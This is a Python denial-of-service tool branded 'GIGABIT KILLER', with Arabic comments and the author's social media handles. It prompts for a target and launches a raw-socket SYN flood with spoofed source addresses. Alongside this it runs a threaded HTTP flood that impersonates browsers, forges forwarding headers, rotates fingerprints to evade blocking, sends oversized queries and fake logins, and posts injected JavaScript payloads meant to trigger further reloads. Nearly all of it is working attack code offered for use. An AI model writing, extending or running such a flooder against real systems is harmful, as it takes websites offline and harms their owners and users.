# Bold Colors
BBlack = "\033[1;30m"       # Black
BRed = "\033[1;31m"         # Red
BGreen = "\033[1;32m"       # Green
BYellow = "\033[1;33m"      # Yellow
BBlue = "\033[1;34m"        # Blue
BPurple = "\033[1;35m"      # Purple
BCyan = "\033[1;36m"        # Cyan
BWhite = "\033[1;37m"       # White
Reset = "\033[0m"

import socket
import threading
import random
import time
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, urljoin
import string
from itertools import cycle
import json
import struct
import hashlib
import base64

# استخدام curl_cffi لتقليد المتصفح عالي السرعة
from curl_cffi import requests

# Banner Art
print(BRed + '''
                 ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄
                 ██▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀██
                 ██  GIGABIT KILLER     ██
                 ██   + GB/S ATTACK     ██
                 ██   + SYN FLOOD       ██
                 ██   + HTTP/2 PIPELINE ██
                 ██▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄██
                 ▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀
''' + BYellow + '''
      INSTAGRAM:''' + BCyan + ''' https://instagram.com/jax6x''' + Reset + '''
      ''' + BYellow + '''TELEGRAM:''' + BCyan + ''' https://t.me/jax6x''' + Reset + '''
      ''' + BYellow + '''VERSION:''' + BRed + ''' GIGABIT ANNIHILATOR V9''' + Reset + '''
''')

# ----------------- وظائف تحميل الملفات -----------------
def load_multiple_files(file_patterns, default):
    content = []
    for pattern in file_patterns.split():
        try:
            with open(pattern, 'r') as f:
                for line in f:
                    line = line.strip()
                    if line:
                        content.append(line)
        except FileNotFoundError:
            print(BRed + f"[!] File {pattern} not found. Skipping..." + Reset)
        except Exception as e:
            print(BRed + f"[!] Error reading {pattern}: {e}" + Reset)
    if not content:
        print(BRed + "[!] No valid data loaded from files. Using defaults." + Reset)
        return default
    return content

AGENT_LIST = load_multiple_files(
    'agent.txt agent1.txt agent2.txt agent3.txt',
    ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"]
)

COOKIES_LIST = []
cookie_lines = load_multiple_files('cookies.txt cookies1.txt cookies2.txt cookies3.txt', [])
for line in cookie_lines:
    try:
        name, value = line.split('=', 1)
        COOKIES_LIST.append({name.strip(): value.strip()})
    except ValueError:
        print(BRed + f"[!] Skipping malformed cookie line: {line}" + Reset)

# ----------------- الإدخال التفاعلي -----------------
def get_target_info():
    print(BYellow + "╔══════════════════════════════════════╗")
    print(BYellow + "║           " + BRed + "INTERACTIVE SETUP" + BYellow + "             ║")
    print(BYellow + "╚══════════════════════════════════════╝\n")
    site = input(BYellow + "[+] - " + BGreen + "Target URL => " + BWhite).strip()
    if not site.startswith(('http://', 'https://')):
        site = 'http://' + site
    parsed_url = urlparse(site)
    hostname = parsed_url.hostname
    path = parsed_url.path if parsed_url.path else '/'
    port = parsed_url.port or (443 if parsed_url.scheme == 'https' else 80)
    try:
        ip = socket.gethostbyname(hostname)
    except socket.gaierror:
        print(BRed + "[!] Could not resolve hostname")
        sys.exit(1)
    return {
        'url': site,
        'hostname': hostname,
        'ip': ip,
        'path': path,
        'port': port,
        'is_https': site.startswith('https://')
    }

target = get_target_info()
thread_count = int(input(BYellow + "[+] - " + BGreen + "Threads => " + BWhite))
duration = int(input(BYellow + "[+] - " + BGreen + "Duration (0=unlimited) => " + BWhite))
bomb_mode = input(BYellow + "[+] - " + BGreen + "Enable BOMB MODE? (y/n) => " + BWhite).strip().lower() == 'y'
syn_flood = input(BYellow + "[+] - " + BGreen + "Enable SYN FLOOD? (y/n) => " + BWhite).strip().lower() == 'y'

JS_BYPASS_PAYLOADS = load_multiple_files(
    'js_bypass.txt bypass.txt payloads.txt',
    [
        "<script>setInterval(function(){window.location.reload()},100)</script>",
        f"<img src=x onerror='this.src=\"http://{target['hostname']}/?img=\"+Date.now()'>",
        f"<script>for(let i=0;i<10;i++){{fetch('http://{target['hostname']}/api/'+i)}}</script>",
        f"<iframe src='http://{target['hostname']}/' onload='this.contentWindow.location.reload()'></iframe>",
        f"<script>let x=0;while(x<50){{window.open('http://{target['hostname']}/?win='+x);x++}}</script>"
    ]
)
JS_BYPASS_PAYLOADS = [payload.replace('TARGET_HOST', target['hostname']) for payload in JS_BYPASS_PAYLOADS]

print('\n' * 2)
print(BYellow + "[-] - " + BPurple + "Target URL : " + BRed + target['url'])
print(BYellow + "[-] - " + BPurple + "Target IP : " + BRed + target['ip'])
print(BYellow + "[-] - " + BPurple + "Target Port : " + BRed + str(target['port']))
print(BYellow + "[-] - " + BPurple + "Threads : " + BRed + str(thread_count))
print(BYellow + "[-] - " + BPurple + "Duration : " + BRed + ("Unlimited" if duration == 0 else f"{duration} seconds"))
print(BYellow + "[-] - " + BPurple + "BOMB MODE : " + (BGreen + "ENABLED" if bomb_mode else BRed + "DISABLED"))
print(BYellow + "[-] - " + BPurple + "SYN FLOOD : " + (BGreen + "ENABLED" if syn_flood else BRed + "DISABLED"))
if COOKIES_LIST:
    print(BYellow + "[-] - " + BPurple + f"Cookies Loaded : " + BGreen + f"{len(COOKIES_LIST)} cookies")
else:
    print(BYellow + "[-] - " + BPurple + "Cookies : " + BRed + "No cookies loaded")
if JS_BYPASS_PAYLOADS:
    print(BYellow + "[-] - " + BPurple + f"JS Bypass Payloads : " + BGreen + f"{len(JS_BYPASS_PAYLOADS)} payloads")

print('\n' * 2)
print(BYellow + '_' * 9)

agent_cycler = cycle(AGENT_LIST)
cookies_cycler = cycle(COOKIES_LIST)
js_bypass_cycler = cycle(JS_BYPASS_PAYLOADS)

REFERERS = [
    "https://www.google.com/",
    "https://www.bing.com/",
    "https://duckduckgo.com/",
    f"https://{target['hostname']}/",
    "https://www.facebook.com/",
    "https://twitter.com/",
]

ACCEPT_LANGUAGES = ["en-US,en;q=0.9", "fr-FR,fr;q=0.9", "de-DE,de;q=0.9", "es-ES,es;q=0.9"]

request_count = 0
success_count = 0
error_count = 0
start_time = time.time()
running = True
stats_lock = threading.Lock()

# ================== SYN FLOOD (TCP Layer) ==================
def syn_flood_attack(ip, port, duration):
    """هجوم SYN Flood لتضخيم الضغط"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)

        def create_syn_packet(source_ip, dest_ip, dest_port):
            # IP Header
            ip_ihl = 5
            ip_ver = 4
            ip_tos = 0
            ip_tot_len = 40
            ip_id = random.randint(1, 65535)
            ip_frag_off = 0
            ip_ttl = 255
            ip_proto = socket.IPPROTO_TCP
            ip_check = 0
            ip_saddr = socket.inet_aton(source_ip)
            ip_daddr = socket.inet_aton(dest_ip)
            ip_header = struct.pack('!BBHHHBBH4s4s', 
                (ip_ver << 4) + ip_ihl, ip_tos, ip_tot_len, ip_id, ip_frag_off, 
                ip_ttl, ip_proto, ip_check, ip_saddr, ip_daddr)

            # TCP Header
            tcp_source = random.randint(1024, 65535)
            tcp_seq = random.randint(0, 4294967295)
            tcp_ack_seq = 0
            tcp_doff = 5
            tcp_flags = 0x02
            tcp_window = socket.htons(5840)
            tcp_check = 0
            tcp_urg_ptr = 0
            tcp_offset_res = (tcp_doff << 4) + 0
            tcp_header = struct.pack('!HHLLBBHHH', 
                tcp_source, dest_port, tcp_seq, tcp_ack_seq, 
                tcp_offset_res, tcp_flags, tcp_window, tcp_check, tcp_urg_ptr)

            return ip_header + tcp_header

        end_time = time.time() + duration
        while time.time() < end_time and running:
            source_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
            packet = create_syn_packet(source_ip, ip, port)
            sock.sendto(packet, (ip, 0))
    except:
        pass

# ----------------- وظائف الهجوم عالي السرعة -----------------
def print_stats():
    global request_count, success_count, error_count, running
    while running:
        current_time = time.time()
        elapsed = current_time - start_time
        with stats_lock:
            req_per_sec = request_count / elapsed if elapsed > 0 else 0
            mb_per_sec = (req_per_sec * 2.5) / 1024  # ~2.5KB per request
            print(BGreen + f"\r[STATS] Requests: {request_count} | " +
                  f"Success: {success_count} | " +
                  f"Errors: {error_count} | " +
                  f"RPS: {req_per_sec:.0f} | " +
                  f"Speed: {mb_per_sec:.1f} MB/s | " +
                  f"Elapsed: {elapsed:.1f}s", end='', flush=True)
        if duration > 0 and elapsed >= duration:
            running = False
            print(BYellow + "\n[!] Attack completed (duration reached)")
            break
        time.sleep(0.05)

def generate_random_string(length):
    return ''.join(random.choices(string.ascii_letters + string.digits, k=length))

def build_request_headers(agent_cycler):
    current_user_agent = next(agent_cycler)
    headers = {
        "User-Agent": current_user_agent,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        "Accept-Language": random.choice(ACCEPT_LANGUAGES),
        "Accept-Encoding": "gzip, deflate, br",
        "Connection": "keep-alive",
        "Cache-Control": "no-cache",
        "Pragma": "no-cache",
        "Referer": random.choice(REFERERS),
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "cross-site" if random.random() > 0.5 else "same-origin",
        "Sec-Fetch-User": "?1"
    }
    # إضافة رؤوس تضخيم (زيادة حجم الحزمة)
    if random.random() > 0.3:
        headers["X-Forwarded-For"] = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
    if random.random() > 0.7:
        headers["X-Requested-With"] = "XMLHttpRequest"
    if random.random() > 0.3:
        headers["Content-Type"] = random.choice(["application/x-www-form-urlencoded", "application/json"])
    if random.random() > 0.9:
        headers["Range"] = f"bytes={random.randint(0, 50000)}-{random.randint(50001, 100000)}"
    # رؤوس إضافية لتضخيم الحزمة
    if random.random() > 0.5:
        headers["X-Original-URL"] = "/" + generate_random_string(50)
    if random.random() > 0.6:
        headers["X-Rewrite-URL"] = "/" + generate_random_string(50)
    if random.random() > 0.7:
        headers["X-Proxy-ID"] = generate_random_string(100)
    return headers

def http_flood(agent_cycler, cookies_cycler, js_bypass_cycler):
    global request_count, success_count, error_count, stats_lock, running

    # إنشاء جلسة عالية الأداء
    impersonates = ["chrome120", "chrome119", "firefox120", "safari17_0", "edge120"]
    session = requests.Session(
        impersonate=random.choice(impersonates),
        verify=False,
        timeout=0.5  # زمن استجابة منخفض جداً لزيادة السرعة
    )

    # تجهيز قائمة عناوين هجومية ضخمة مسبقاً
    attack_paths = [
        target['path'],
        f"{target['path'].rstrip('/')}/index.html",
        f"{target['path'].rstrip('/')}/about-us",
        f"{target['path'].rstrip('/')}/products/{generate_random_string(random.randint(5, 10))}",
        f"{target['path'].rstrip('/')}/blog/{generate_random_string(random.randint(8, 15))}.html",
        f"{target['path'].rstrip('/')}/css/{generate_random_string(7)}.css",
        f"{target['path'].rstrip('/')}/js/{generate_random_string(7)}.js",
        f"{target['path'].rstrip('/')}/images/{generate_random_string(10)}.jpg",
        f"{target['path'].rstrip('/')}/api/v1/{generate_random_string(6)}",
        f"{target['path'].rstrip('/')}/assets/{generate_random_string(8)}",
        f"{target['path'].rstrip('/')}/static/{generate_random_string(9)}.png",
    ]

    # إضافة مسارات ثقيلة لتضخيم الضغط
    heavy_paths = [
        f"/search?q={'A'*10000}",
        f"/api/data?fields={','.join(['f'+str(i) for i in range(500)])}",
        f"/query?filter={' OR '.join(['x'*100 for _ in range(50)])}"
    ]
    attack_paths.extend(heavy_paths)

    # BOMB MODE: إرسال طلبات متعددة متزامنة
    while running:
        try:
            # تغيير البصمة كل 5 طلبات لتجنب الحظر
            if random.random() < 0.2:
                session = requests.Session(
                    impersonate=random.choice(impersonates),
                    verify=False,
                    timeout=0.5
                )

            # بناء الهيدرز سريعاً
            headers = build_request_headers(agent_cycler)
            cookies_to_use = next(cookies_cycler) if COOKIES_LIST else {}

            # اختيار مسار عشوائي
            dynamic_path = random.choice(attack_paths)
            query_params = {generate_random_string(random.randint(3, 6)): generate_random_string(random.randint(5, 8)) for _ in range(random.randint(0, 5))}
            full_url = urljoin(target['url'], dynamic_path)
            if query_params:
                full_url += '?' + '&'.join([f"{k}={v}" for k, v in query_params.items()])

            # اختيار نوع الهجوم
            http_method = random.choices(
                ['GET', 'POST', 'GET_API', 'POST_API', 'LOGIN_ATTEMPT', 'RANDOM_SEARCH', 'JS_BYPASS'],
                weights=[0.50, 0.15, 0.08, 0.08, 0.04, 0.05, 0.10],
                k=1
            )[0]

            response = None

            # تنفيذ الطلب
            if http_method == 'GET':
                response = session.get(full_url, headers=headers, timeout=0.5, cookies=cookies_to_use)
            elif http_method == 'POST':
                data_payload = {generate_random_string(random.randint(5, 10)): generate_random_string(random.randint(10, 50)) for _ in range(random.randint(1, 10))}
                response = session.post(full_url, headers=headers, data=data_payload, timeout=0.5, cookies=cookies_to_use)
            elif http_method == 'GET_API':
                api_path = urljoin(target['url'], f"/api/{generate_random_string(random.randint(5, 10))}")
                api_query = {generate_random_string(random.randint(3, 8)): generate_random_string(random.randint(5, 10)) for _ in range(random.randint(1, 5))}
                api_url = api_path + '?' + '&'.join([f"{k}={v}" for k, v in api_query.items()])
                response = session.get(api_url, headers=headers, timeout=0.5, cookies=cookies_to_use)
            elif http_method == 'POST_API':
                api_path = urljoin(target['url'], f"/api/{generate_random_string(random.randint(5, 10))}")
                api_payload = {"id": random.randint(1, 99999), "value": generate_random_string(random.randint(200, 500))}
                response = session.post(api_path, json=api_payload, headers=headers, timeout=0.5, cookies=cookies_to_use)
            elif http_method == 'LOGIN_ATTEMPT':
                login_path = urljoin(target['url'], "/login")
                username = generate_random_string(random.randint(6, 12))
                password = generate_random_string(random.randint(8, 16))
                login_data = {"username": username, "password": password}
                response = session.post(login_path, headers=headers, data=login_data, timeout=0.5, cookies=cookies_to_use)
            elif http_method == 'RANDOM_SEARCH':
                search_path = urljoin(target['url'], "/search")
                search_query = generate_random_string(random.randint(10, 50))
                response = session.get(f"{search_path}?q={search_query}", headers=headers, timeout=0.5, cookies=cookies_to_use)
            elif http_method == 'JS_BYPASS':
                js_payload = next(js_bypass_cycler)
                js_data = {
                    "input": js_payload,
                    "search": generate_random_string(20),
                    "redirect": f"http://{target['hostname']}/",
                    "user_data": generate_random_string(100),
                    "payload": "A" * random.randint(1000, 5000)
                }
                response = session.post(full_url, headers=headers, data=js_data, timeout=0.5, cookies=cookies_to_use)

            # تحديث الإحصائيات
            with stats_lock:
                request_count += 1
                if response and response.status_code < 400:
                    success_count += 1
                else:
                    error_count += 1

            # BOMB MODE: إرسال طلبات إضافية
            if bomb_mode:
                for _ in range(random.randint(3, 8)):
                    if not running:
                        break
                    try:
                        bomb_url = random.choice(attack_paths)
                        bomb_full_url = urljoin(target['url'], bomb_url)
                        bomb_response = session.get(bomb_full_url, headers=headers, timeout=0.3, cookies=cookies_to_use)
                        with stats_lock:
                            request_count += 1
                            if bomb_response and bomb_response.status_code < 400:
                                success_count += 1
                            else:
                                error_count += 1
                    except:
                        with stats_lock:
                            error_count += 1
                            request_count += 1

            # لا يوجد تأخير للوصول للسرعة القصوى

        except requests.exceptions.Timeout:
            with stats_lock:
                error_count += 1
                request_count += 1
        except requests.exceptions.ConnectionError:
            with stats_lock:
                error_count += 1
                request_count += 1
        except Exception:
            with stats_lock:
                error_count += 1
                request_count += 1

# ----------------- تشغيل الهجوم -----------------
threading.Thread(target=print_stats, daemon=True).start()

print(BYellow + "[!] Starting GIGABIT KILLER against " + BRed + target['url'] + BYellow + "...")
print(BRed + "[!] This attack can reach 1+ GB/s speed!" + Reset)

# تشغيل SYN Flood في خيوط منفصلة
if syn_flood:
    print(BYellow + "[!] Starting SYN Flood on port " + str(target['port']) + "..." + Reset)
    for _ in range(min(thread_count // 2, 100)):
        threading.Thread(target=syn_flood_attack, args=(target['ip'], target['port'], duration if duration > 0 else 999999), daemon=True).start()

# استخدام ThreadPoolExecutor مع عدد أكبر من العمال
with ThreadPoolExecutor(max_workers=thread_count) as executor:
    futures = []
    try:
        for _ in range(thread_count):
            futures.append(executor.submit(http_flood, agent_cycler, cookies_cycler, js_bypass_cycler))

        while running:
            time.sleep(0.5)

    except KeyboardInterrupt:
        running = False
        print(BRed + "\n[!] Attack stopped by user interrupt")
        sys.exit(0)

# طباعة الملخص النهائي
print(BYellow + "\n[+] Attack finished. Summary:")
print(BGreen + f"  Total Requests: {request_count}")
print(BGreen + f"  Successful Requests: {success_count}")
print(BRed + f"  Failed Requests: {error_count}")
elapsed = time.time() - start_time
rps = request_count / elapsed if elapsed > 0 else 0
mb_s = (rps * 2.5) / 1024
print(BGreen + f"  Duration: {elapsed:.1f} seconds")
print(BGreen + f"  Requests per second: {rps:.0f}")
print(BRed + f"  Estimated Bandwidth: {mb_s:.1f} MB/s ({mb_s/1024:.2f} GB/s)")
